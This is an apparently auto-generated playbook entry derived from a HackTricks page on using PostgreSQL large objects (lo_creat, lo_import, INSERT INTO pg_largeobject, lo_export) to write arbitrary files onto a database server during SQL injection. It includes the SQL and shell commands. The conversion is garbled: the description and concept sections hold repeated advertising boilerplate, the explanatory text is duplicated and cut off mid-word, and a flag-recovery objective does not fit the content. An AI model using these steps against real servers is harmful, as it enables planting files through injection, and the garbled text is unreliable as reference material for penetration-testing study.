# big binary files upload postgresql

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-169AFC7989255559`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/sql-injection/postgresql-injection/big-binary-files-upload-postgresql.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/postgresql-injection/big-binary-files-upload-postgresql.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Objective

Reproduce the documented solution for big binary files upload postgresql and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PostgreSQL Large Objects
- PostgreSQL Large Objects (command 2)
- PostgreSQL Large Objects (command 3)
- Using `lo_creat` & Base64

## Tools

file

## Phases

### analysis: PostgreSQL Large Objects

PostgreSQL offers a structure known as large objects, accessible via the pg_largeobject table, designed for storing large data types, such as images or PDF documents. This approach is advantageous over the COPY TO function as it enables the exportation of data back to the file system, ensuring an exact replica of the original file is maintained. For storing a complete file within this table, an object must be created in the pg_largeobject table (identified by a LOID), followed by the insertion o

```bash
split -b 2048 your_file # Creates 2KB sized files
```

### analysis: PostgreSQL Large Objects (command 2)

PostgreSQL offers a structure known as large objects, accessible via the pg_largeobject table, designed for storing large data types, such as images or PDF documents. This approach is advantageous over the COPY TO function as it enables the exportation of data back to the file system, ensuring an exact replica of the original file is maintained. For storing a complete file within this table, an object must be created in the pg_largeobject table (identified by a LOID), followed by the insertion o

```bash
base64 -w 0  # Encodes in Base64 in one line
xxd -ps -c 99999999999  # Encodes in Hex in one line
```

### analysis: PostgreSQL Large Objects (command 3)

PostgreSQL offers a structure known as large objects, accessible via the pg_largeobject table, designed for storing large data types, such as images or PDF documents. This approach is advantageous over the COPY TO function as it enables the exportation of data back to the file system, ensuring an exact replica of the original file is maintained. For storing a complete file within this table, an object must be created in the pg_largeobject table (identified by a LOID), followed by the insertion o

Documented artifact:
select loid, pageno, encode(data, 'escape') from pg_largeobject;

### analysis: Using `lo_creat` & Base64

To store binary data, a LOID is first created: In situations requiring precise control, such as exploiting a Blind SQL Injection, lo_create is preferred for specifying a fixed LOID. Data chunks can then be inserted as follows: To export and potentially delete the large object after use:

Documented artifact:
SELECT lo_creat(-1);       -- Creates a new, empty large object
SELECT lo_create(173454);  -- Attempts to create a large object with a specific OID

### analysis: Using `lo_creat` & Base64 (command 2)

To store binary data, a LOID is first created: In situations requiring precise control, such as exploiting a Blind SQL Injection, lo_create is preferred for specifying a fixed LOID. Data chunks can then be inserted as follows: To export and potentially delete the large object after use:

Documented artifact:
INSERT INTO pg_largeobject (loid, pageno, data) VALUES (173454, 0, decode('', 'base64'));
INSERT INTO pg_largeobject (loid, pageno, data) VALUES (173454, 1, decode('', 'base64'));

### analysis: Using `lo_creat` & Base64 (command 3)

To store binary data, a LOID is first created: In situations requiring precise control, such as exploiting a Blind SQL Injection, lo_create is preferred for specifying a fixed LOID. Data chunks can then be inserted as follows: To export and potentially delete the large object after use:

Documented artifact:
SELECT lo_export(173454, '/tmp/your_file');
SELECT lo_unlink(173454);  -- Deletes the specified large object

### analysis: Using `lo_import` & Hex

The lo_import function can be utilized to create and specify a LOID for a large object: Following object creation, data is inserted per page, ensuring each chunk does not exceed 2KB: To complete the process, the data is exported and the large object is deleted:

Documented artifact:
select lo_import('/path/to/file');
select lo_import('/path/to/file', 173454);

### analysis: Using `lo_import` & Hex (command 2)

The lo_import function can be utilized to create and specify a LOID for a large object: Following object creation, data is inserted per page, ensuring each chunk does not exceed 2KB: To complete the process, the data is exported and the large object is deleted:

Documented artifact:
update pg_largeobject set data=decode('', 'hex') where loid=173454 and pageno=0;
update pg_largeobject set data=decode('', 'hex') where loid=173454 and pageno=1;

### analysis: Using `lo_import` & Hex (command 3)

The lo_import function can be utilized to create and specify a LOID for a large object: Following object creation, data is inserted per page, ensuring each chunk does not exceed 2KB: To complete the process, the data is exported and the large object is deleted:

Documented artifact:
select lo_export(173454, '/path/to/your_file');
select lo_unlink(173454);  -- Deletes the specified large object

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/sql-injection/postgresql-injection/big-binary-files-upload-postgresql.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/postgresql-injection/big-binary-files-upload-postgresql.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
